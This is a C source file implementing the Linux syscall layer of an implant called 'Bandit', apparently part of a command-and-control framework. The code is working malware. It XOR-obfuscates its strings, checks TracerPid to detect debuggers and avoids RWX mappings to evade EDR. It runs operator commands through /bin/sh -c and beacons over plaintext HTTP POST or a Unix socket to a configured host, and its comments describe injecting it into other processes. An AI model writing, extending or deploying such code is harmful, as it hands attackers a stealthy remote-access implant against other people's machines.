/*
 * lin.c — Linux OS layer for Bandit, x86-64 and arm64. Raw syscalls only:
 * there is no libc in the link, so every primitive here is a syscall
 * instruction.
 *
 * The two architectures share everything except the numbers and the trap
 * sequence. aarch64 is not a cosmetic variant of x86-64 here — asm-generic's
 * table is a completely different numbering, and two calls simply do not exist
 * on aarch64 (`fork` and `dup2`), so both are expressed through the primitives
 * that do: `clone(SIGCHLD,…)` and `dup3`. Those work on x86-64 too, so there is
 * ONE code path rather than two, which is the only way this file stays
 * reviewable.
 *
 * Status: compile-/link-verified on both architectures, and E2E-verified on
 * arm64 (Ubuntu 26.04, kernel 7.0.0) — see bandit-src/README.md for the
 * per-component table.
 *
 * Two honest limits that shape how the Linux build should be used, and which
 * the generator refuses to let an operator walk into silently:
 *   - tr_http speaks PLAINTEXT HTTP/1.1 and takes a LITERAL IPv4 address. There
 *     is no TLS (a TLS client does not fit in this budget) and no DNS resolver.
 *     That is why the Linux recommendation is the local plane or a
 *     handler-Rascal on a known internal address, not direct internet egress.
 *   - the domain-join gate cannot be answered on Linux and reports "unknown"
 *     rather than guessing (pkg/evasion/keying.go's skipped semantics).
 */
#include "bandit.h"

#if defined(__aarch64__)

/* asm-generic/unistd.h — the numbering every new Linux port uses. */
#define SYS_dup3           24
#define SYS_openat         56
#define SYS_close          57
#define SYS_pipe2          59
#define SYS_read           63
#define SYS_write          64
#define SYS_exit           93
#define SYS_nanosleep      101
#define SYS_clock_gettime  113
#define SYS_sched_getaffinity 123
#define SYS_uname          160
#define SYS_getpid         172
#define SYS_sysinfo        179
#define SYS_socket         198
#define SYS_connect        203
#define SYS_munmap         215
#define SYS_clone          220
#define SYS_execve         221
#define SYS_mmap           222
#define SYS_mprotect       226
#define SYS_wait4          260

static i64 sys6(i64 n, i64 a, i64 b, i64 c, i64 d, i64 e, i64 f) {
    register i64 x8 __asm__("x8") = n;
    register i64 x0 __asm__("x0") = a;
    register i64 x1 __asm__("x1") = b;
    register i64 x2 __asm__("x2") = c;
    register i64 x3 __asm__("x3") = d;
    register i64 x4 __asm__("x4") = e;
    register i64 x5 __asm__("x5") = f;
    __asm__ __volatile__("svc #0"
                         : "+r"(x0)
                         : "r"(x8), "r"(x1), "r"(x2), "r"(x3), "r"(x4), "r"(x5)
                         : "memory", "cc");
    return x0;
}

#else /* x86-64 */

#define SYS_read           0
#define SYS_write          1
#define SYS_close          3
#define SYS_mmap           9
#define SYS_mprotect       10
#define SYS_munmap         11
#define SYS_nanosleep      35
#define SYS_socket         41
#define SYS_connect        42
#define SYS_clone          56
#define SYS_execve         59
#define SYS_exit           60
#define SYS_wait4          61
#define SYS_uname          63
#define SYS_sysinfo        99
#define SYS_getpid         39
#define SYS_sched_getaffinity 204
#define SYS_clock_gettime  228
#define SYS_openat         257
#define SYS_dup3           292
#define SYS_pipe2          293

static i64 sys6(i64 n, i64 a, i64 b, i64 c, i64 d, i64 e, i64 f) {
    i64 r;
    register i64 r10 __asm__("r10") = d;
    register i64 r8  __asm__("r8")  = e;
    register i64 r9  __asm__("r9")  = f;
    __asm__ __volatile__("syscall"
                         : "=a"(r)
                         : "a"(n), "D"(a), "S"(b), "d"(c), "r"(r10), "r"(r8), "r"(r9)
                         : "rcx", "r11", "memory");
    return r;
}

#endif

#define AT_FDCWD          (-100)
#define O_RDONLY          0
#define PROT_RW           0x3
#define PROT_RX           0x5
#define MAP_PRIVATE_ANON  0x22
#define AF_INET           2
#define AF_UNIX           1
#define SOCK_STREAM       1
#define SIGCHLD           17

#define X(c) ((u8)((c) ^ 0x5A))

#define sys0(n)                sys6((n), 0, 0, 0, 0, 0, 0)
#define sys1(n, a)             sys6((n), (i64)(a), 0, 0, 0, 0, 0)
#define sys2(n, a, b)          sys6((n), (i64)(a), (i64)(b), 0, 0, 0, 0)
#define sys3(n, a, b, c)       sys6((n), (i64)(a), (i64)(b), (i64)(c), 0, 0, 0)
#define sys4(n, a, b, c, d)    sys6((n), (i64)(a), (i64)(b), (i64)(c), (i64)(d), 0, 0)
#define sys6m(n, a, b, c, d, e, f) sys6((n), (i64)(a), (i64)(b), (i64)(c), (i64)(d), (i64)(e), (i64)(f))

/* do_fork: aarch64 has no fork syscall at all, and clone with newsp=0 and
 * SIGCHLD is exactly fork's semantics on both architectures — the child
 * continues on the same (copy-on-write) stack. The remaining clone arguments
 * are all NULL, which is why the x86-64/aarch64 difference in their ORDER
 * (parent_tid, child_tid, tls vs parent_tid, tls, child_tid) cannot matter
 * here. It would matter the moment any of them became non-NULL. */
static i64 do_fork(void) { return sys6m(SYS_clone, SIGCHLD, 0, 0, 0, 0, 0); }

/* Bandit resolves nothing on Linux — there is no export table to walk. The
 * module ABI keeps the slot so a module is source-compatible across both OSes;
 * it answers NULL here, and a module that needs it must say so. */
void *os_resolve(u32 mod_hash, u32 fn_hash) {
    (void)mod_hash; (void)fn_hash;
    return NULLPTR;
}

void *os_alloc(u64 n) {
    i64 r = sys6m(SYS_mmap, 0, n, PROT_RW, MAP_PRIVATE_ANON, -1, 0);
    if (r < 0 && r > -4096) return NULLPTR;
    return (void *)r;
}

int os_protect_rx(void *p, u64 n) {
    /* RW -> RX. Never RWX: a PROT_READ|PROT_WRITE|PROT_EXEC anonymous mapping
     * is one of the cheapest things a Linux EDR can alert on. */
    i64 r;
    if (!p) return -1;
    r = sys3(SYS_mprotect, p, n, PROT_RX);
    return (r == 0) ? 0 : -1;
}

void os_release(void *p, u64 n) {
    if (p) sys2(SYS_munmap, p, n);
}

void os_sleep_ms(u32 ms) {
    i64 ts[2];
    ts[0] = (i64)(ms / 1000);
    ts[1] = (i64)(ms % 1000) * 1000000;
    sys2(SYS_nanosleep, ts, 0);
}

void os_exit(int code) {
    /* SYS_exit ends this thread only, the Linux counterpart of
     * RtlExitUserThread — an injected blob must not take the host down. */
    sys1(SYS_exit, code);
}

u64 os_tick(void) {
    i64 ts[2];
    ts[0] = 0; ts[1] = 0;
    sys2(SYS_clock_gettime, 0 /* CLOCK_REALTIME */, ts);
    return (u64)ts[0] * 1000000000ull + (u64)ts[1];
}

u32 os_pid(void) {
    return (u32)sys0(SYS_getpid);
}

int os_hostname(u8 *out, u64 cap) {
    u8 uts[390];
    u64 i = 0;
    b_memset(uts, 0, sizeof(uts));
    if (sys1(SYS_uname, uts) < 0) return -1;
    /* struct utsname: sysname[65], nodename[65], ... */
    while (i + 1 < cap && uts[65 + i]) { out[i] = uts[65 + i]; i++; }
    out[i] = 0;
    return (int)i;
}

/* read_proc opens a path (built on the stack from an obfuscated array) and reads
 * up to cap bytes. Used for /proc reads; there is no libc stdio here. */
static i64 read_proc(const u8 *obf, u64 obf_n, u8 *out, u64 cap) {
    u8 path[64];
    i64 fd, got;
    u64 i;
    if (obf_n >= sizeof(path)) return -1;
    for (i = 0; i < obf_n; i++) path[i] = (u8)(obf[i] ^ 0x5A);
    path[obf_n] = 0;
    fd = sys4(SYS_openat, AT_FDCWD, path, O_RDONLY, 0);
    if (fd < 0) return -1;
    got = sys3(SYS_read, fd, out, cap);
    sys1(SYS_close, fd);
    return got;
}

int os_username(u8 *out, u64 cap) {
    /* /proc/self/environ, scanning for USER= then LOGNAME=. getenv() needs a
     * libc-initialised environ pointer, which an injected blob does not have. */
    static const u8 O_ENV[] = { X('/'),X('p'),X('r'),X('o'),X('c'),X('/'),X('s'),X('e'),
                                X('l'),X('f'),X('/'),X('e'),X('n'),X('v'),X('i'),X('r'),
                                X('o'),X('n') };
    u8 buf[2048];
    i64 n;
    u64 i;
    n = read_proc(O_ENV, sizeof(O_ENV), buf, sizeof(buf));
    if (n <= 0) return -1;
    for (i = 0; (i64)i + 5 < n; i++) {
        if (i != 0 && buf[i - 1] != 0) continue;
        if (buf[i] == 'U' && buf[i + 1] == 'S' && buf[i + 2] == 'E' &&
            buf[i + 3] == 'R' && buf[i + 4] == '=') {
            u64 o = 0, j = i + 5;
            while ((i64)j < n && buf[j] && o + 1 < cap) out[o++] = buf[j++];
            out[o] = 0;
            return (int)o;
        }
    }
    return -1;
}

int os_domain_joined(void) {
    /* Not answerable without an identity stack (sssd/winbind/realmd all live
     * above this layer). -1 = unknown, which entry.c reports as a SKIPPED gate
     * rather than a failed one. */
    return -1;
}

u32 os_cpus(void) {
    u64 mask[16];
    i64 r;
    u32 n = 0;
    u64 i;
    b_memset(mask, 0, sizeof(mask));
    r = sys3(SYS_sched_getaffinity, 0, sizeof(mask), mask);
    if (r <= 0) return 0;
    for (i = 0; i < (u64)r / 8 && i < 16; i++) {
        u64 v = mask[i];
        while (v) { n += (u32)(v & 1); v >>= 1; }
    }
    return n;
}

u64 os_ram_mb(void) {
    u8 si[128];
    u64 total, unit;
    b_memset(si, 0, sizeof(si));
    if (sys1(SYS_sysinfo, si) < 0) return 0;
    total = *(u64 *)(si + 32);     /* totalram  */
    unit  = (u64)(*(u32 *)(si + 104)); /* mem_unit */
    if (unit == 0) unit = 1;
    return (total * unit) / (1024 * 1024);
}

int os_debugged(void) {
    static const u8 O_STAT[] = { X('/'),X('p'),X('r'),X('o'),X('c'),X('/'),X('s'),X('e'),
                                 X('l'),X('f'),X('/'),X('s'),X('t'),X('a'),X('t'),X('u'),X('s') };
    u8 buf[4096];
    i64 n;
    u64 i;
    n = read_proc(O_STAT, sizeof(O_STAT), buf, sizeof(buf));
    if (n <= 0) return 0;
    for (i = 0; (i64)i + 11 < n; i++) {
        if (buf[i] == 'T' && buf[i + 1] == 'r' && buf[i + 2] == 'a' && buf[i + 3] == 'c' &&
            buf[i + 4] == 'e' && buf[i + 5] == 'r' && buf[i + 6] == 'P' && buf[i + 7] == 'i' &&
            buf[i + 8] == 'd') {
            u64 j = i + 9;
            while ((i64)j < n && (buf[j] == ':' || buf[j] == ' ' || buf[j] == '\t')) j++;
            return ((i64)j < n && buf[j] != '0');
        }
    }
    return 0;
}

/* ------------------------------------------------------------------ */
/* exec — /bin/sh -c <command>                                         */
/* ------------------------------------------------------------------ */

int os_exec(const u8 *cmd, u64 len, void (*out)(void *, const u8 *, u64), void *ctx) {
    static const u8 O_SH[] = { X('/'),X('b'),X('i'),X('n'),X('/'),X('s'),X('h') };
    static const u8 O_C[]  = { X('-'),X('c') };
    /* pipe2 writes two 32-bit ints, NOT two longs. This was an i64[2] and the
     * bug it produced is worth naming: both descriptors landed packed into
     * fds[0] (low word = read end, high word = write end) while fds[1] kept its
     * -1, so the parent's close(fds[1]) closed nothing, the write end stayed
     * open in the parent, and read() never saw EOF. The implant beaconed
     * happily and then hung FOREVER on its first exec — on both architectures.
     * All seven build gates and every KAT passed with it present; only running
     * it found it. */
    i32 fds[2];
    i64 pid;
    u8 sh[16], dc[4];
    u8 *buf;
    u64 i;

    if (len > 8192) return -1;
    for (i = 0; i < sizeof(O_SH); i++) sh[i] = (u8)(O_SH[i] ^ 0x5A);
    sh[sizeof(O_SH)] = 0;
    for (i = 0; i < sizeof(O_C); i++) dc[i] = (u8)(O_C[i] ^ 0x5A);
    dc[sizeof(O_C)] = 0;

    buf = (u8 *)os_alloc(len + 1);
    if (!buf) return -1;
    b_memcpy(buf, cmd, len);
    buf[len] = 0;

    fds[0] = fds[1] = -1;
    if (sys2(SYS_pipe2, fds, 0) < 0) {
        os_release(buf, len + 1);
        return -1;
    }

    pid = do_fork();
    if (pid == 0) {
        char *argv[4];
        sys3(SYS_dup3, fds[1], 1, 0);
        sys3(SYS_dup3, fds[1], 2, 0);
        sys1(SYS_close, fds[0]);
        sys1(SYS_close, fds[1]);
        argv[0] = (char *)sh;
        argv[1] = (char *)dc;
        argv[2] = (char *)buf;
        argv[3] = NULLPTR;
        sys3(SYS_execve, sh, argv, 0);
        sys1(SYS_exit, 127);
    }
    sys1(SYS_close, fds[1]);
    if (pid < 0) {
        sys1(SYS_close, fds[0]);
        os_release(buf, len + 1);
        return -1;
    }

    for (;;) {
        u8 chunk[1024];
        i64 got = sys3(SYS_read, fds[0], chunk, sizeof(chunk));
        if (got <= 0) break;
        if (out) out(ctx, chunk, (u64)got);
    }
    sys1(SYS_close, fds[0]);
    sys4(SYS_wait4, pid, 0, 0, 0);
    b_memset(buf, 0, len + 1);
    os_release(buf, len + 1);
    return 0;
}

/* ------------------------------------------------------------------ */
/* transport: plaintext HTTP/1.1 over a raw socket                     */
/* ------------------------------------------------------------------ */

static int parse_ipv4(const u8 *s, u64 n, u8 ip[4]) {
    u64 i = 0;
    int part = 0;
    while (part < 4) {
        u32 v = 0;
        int digits = 0;
        while (i < n && s[i] >= '0' && s[i] <= '9') {
            v = v * 10 + (u32)(s[i] - '0');
            i++;
            digits++;
            if (v > 255 || digits > 3) return -1;
        }
        if (digits == 0) return -1;
        ip[part++] = (u8)v;
        if (part < 4) {
            if (i >= n || s[i] != '.') return -1;
            i++;
        }
    }
    return (i == n) ? 0 : -1;
}

static u64 put_dec(u8 *out, u64 v) {
    u8 tmp[24];
    u64 n = 0, i;
    if (v == 0) { out[0] = '0'; return 1; }
    while (v) { tmp[n++] = (u8)('0' + (v % 10)); v /= 10; }
    for (i = 0; i < n; i++) out[i] = tmp[n - 1 - i];
    return n;
}

i64 tr_http(const bandit_cfg_t *c, const u8 *up, u64 up_len, u8 *dn, u64 cap) {
    static const u8 O_REQ1[] = { X('P'),X('O'),X('S'),X('T'),X(' ') };
    static const u8 O_REQ2[] = { X(' '),X('H'),X('T'),X('T'),X('P'),X('/'),X('1'),X('.'),X('1'),
                                 X('\r'),X('\n'),X('H'),X('o'),X('s'),X('t'),X(':'),X(' ') };
    static const u8 O_REQ3[] = { X('\r'),X('\n'),
                                 X('C'),X('o'),X('n'),X('t'),X('e'),X('n'),X('t'),X('-'),
                                 X('T'),X('y'),X('p'),X('e'),X(':'),X(' '),
                                 X('a'),X('p'),X('p'),X('l'),X('i'),X('c'),X('a'),X('t'),
                                 X('i'),X('o'),X('n'),X('/'),X('j'),X('s'),X('o'),X('n'),
                                 X('\r'),X('\n'),
                                 X('C'),X('o'),X('n'),X('n'),X('e'),X('c'),X('t'),X('i'),
                                 X('o'),X('n'),X(':'),X(' '),
                                 X('c'),X('l'),X('o'),X('s'),X('e'),X('\r'),X('\n'),
                                 X('C'),X('o'),X('n'),X('t'),X('e'),X('n'),X('t'),X('-'),
                                 X('L'),X('e'),X('n'),X('g'),X('t'),X('h'),X(':'),X(' ') };
    static const u8 O_CRLF2[] = { X('\r'),X('\n'),X('\r'),X('\n') };

    u8 ip[4];
    u8 sa[16];
    i64 fd, r;
    u8 *req;
    u64 o = 0, i, reqcap;
    i64 total = 0;

    if (parse_ipv4(c->host, c->host_len, ip) != 0) return -1;

    fd = sys3(SYS_socket, AF_INET, SOCK_STREAM, 0);
    if (fd < 0) return -1;

    b_memset(sa, 0, sizeof(sa));
    sa[0] = AF_INET; sa[1] = 0;
    sa[2] = (u8)(c->port >> 8); sa[3] = (u8)(c->port & 0xFF);   /* network order */
    sa[4] = ip[0]; sa[5] = ip[1]; sa[6] = ip[2]; sa[7] = ip[3];
    if (sys3(SYS_connect, fd, sa, 16) < 0) { sys1(SYS_close, fd); return -1; }

    reqcap = sizeof(O_REQ1) + BANDIT_PATH_MAX + sizeof(O_REQ2) + BANDIT_HOST_MAX + 24 +
             sizeof(O_REQ3) + sizeof(O_CRLF2) + up_len + 32;
    req = (u8 *)os_alloc(reqcap);
    if (!req) { sys1(SYS_close, fd); return -1; }

#define PUTOBF(arr) do { for (i = 0; i < sizeof(arr); i++) req[o++] = (u8)((arr)[i] ^ 0x5A); } while (0)
    PUTOBF(O_REQ1);
    b_memcpy(req + o, c->path, c->path_len); o += c->path_len;
    PUTOBF(O_REQ2);
    b_memcpy(req + o, c->host, c->host_len); o += c->host_len;
    PUTOBF(O_REQ3);
    o += put_dec(req + o, up_len);
    PUTOBF(O_CRLF2);
#undef PUTOBF
    b_memcpy(req + o, up, up_len); o += up_len;

    r = sys3(SYS_write, fd, req, o);
    b_memset(req, 0, reqcap);
    os_release(req, reqcap);
    if (r != (i64)o) { sys1(SYS_close, fd); return -1; }

    for (;;) {
        i64 got = sys3(SYS_read, fd, dn + total, cap - (u64)total);
        if (got <= 0) break;
        total += got;
        if ((u64)total >= cap) break;
    }
    sys1(SYS_close, fd);

    /* strip the status line and headers: find CRLFCRLF */
    for (i = 0; (i64)i + 3 < total; i++) {
        if (dn[i] == '\r' && dn[i + 1] == '\n' && dn[i + 2] == '\r' && dn[i + 3] == '\n') {
            u64 body = i + 4;
            u64 blen = (u64)total - body;
            b_memcpy(dn, dn + body, blen);
            return (i64)blen;
        }
    }
    return 0;
}

/* ------------------------------------------------------------------ */
/* transport: AF_UNIX stream (local plane)                             */
/* ------------------------------------------------------------------ */

i64 tr_local(const bandit_cfg_t *c, const u8 *up, u64 up_len, u8 *dn, u64 cap) {
    u8 sa[110 + 2];
    u8 hdr[4];
    i64 fd, r;
    u64 want, total = 0;

    if (c->pipe_len == 0 || c->pipe_len > 100) return -1;

    fd = sys3(SYS_socket, AF_UNIX, SOCK_STREAM, 0);
    if (fd < 0) return -1;

    b_memset(sa, 0, sizeof(sa));
    sa[0] = AF_UNIX; sa[1] = 0;
    b_memcpy(sa + 2, c->pipe, c->pipe_len);
    if (sys3(SYS_connect, fd, sa, 2 + c->pipe_len + 1) < 0) { sys1(SYS_close, fd); return -1; }

    /* [4-byte LE length][frame] — see the framing note in bandit.h */
    hdr[0] = (u8)up_len; hdr[1] = (u8)(up_len >> 8);
    hdr[2] = (u8)(up_len >> 16); hdr[3] = (u8)(up_len >> 24);
    if (sys3(SYS_write, fd, hdr, 4) != 4) { sys1(SYS_close, fd); return -1; }
    r = sys3(SYS_write, fd, up, up_len);
    if (r != (i64)up_len) { sys1(SYS_close, fd); return -1; }

    /* read the reply length, then exactly that many bytes */
    total = 0;
    while (total < 4) {
        i64 got = sys3(SYS_read, fd, hdr + total, 4 - total);
        if (got <= 0) { sys1(SYS_close, fd); return 0; }
        total += (u64)got;
    }
    want = (u64)hdr[0] | ((u64)hdr[1] << 8) | ((u64)hdr[2] << 16) | ((u64)hdr[3] << 24);
    if (want == 0 || want > cap) { sys1(SYS_close, fd); return 0; }

    total = 0;
    while (total < want) {
        i64 got = sys3(SYS_read, fd, dn + total, want - total);
        if (got <= 0) break;
        total += (u64)got;
    }
    sys1(SYS_close, fd);
    return (total == want) ? (i64)total : 0;
}
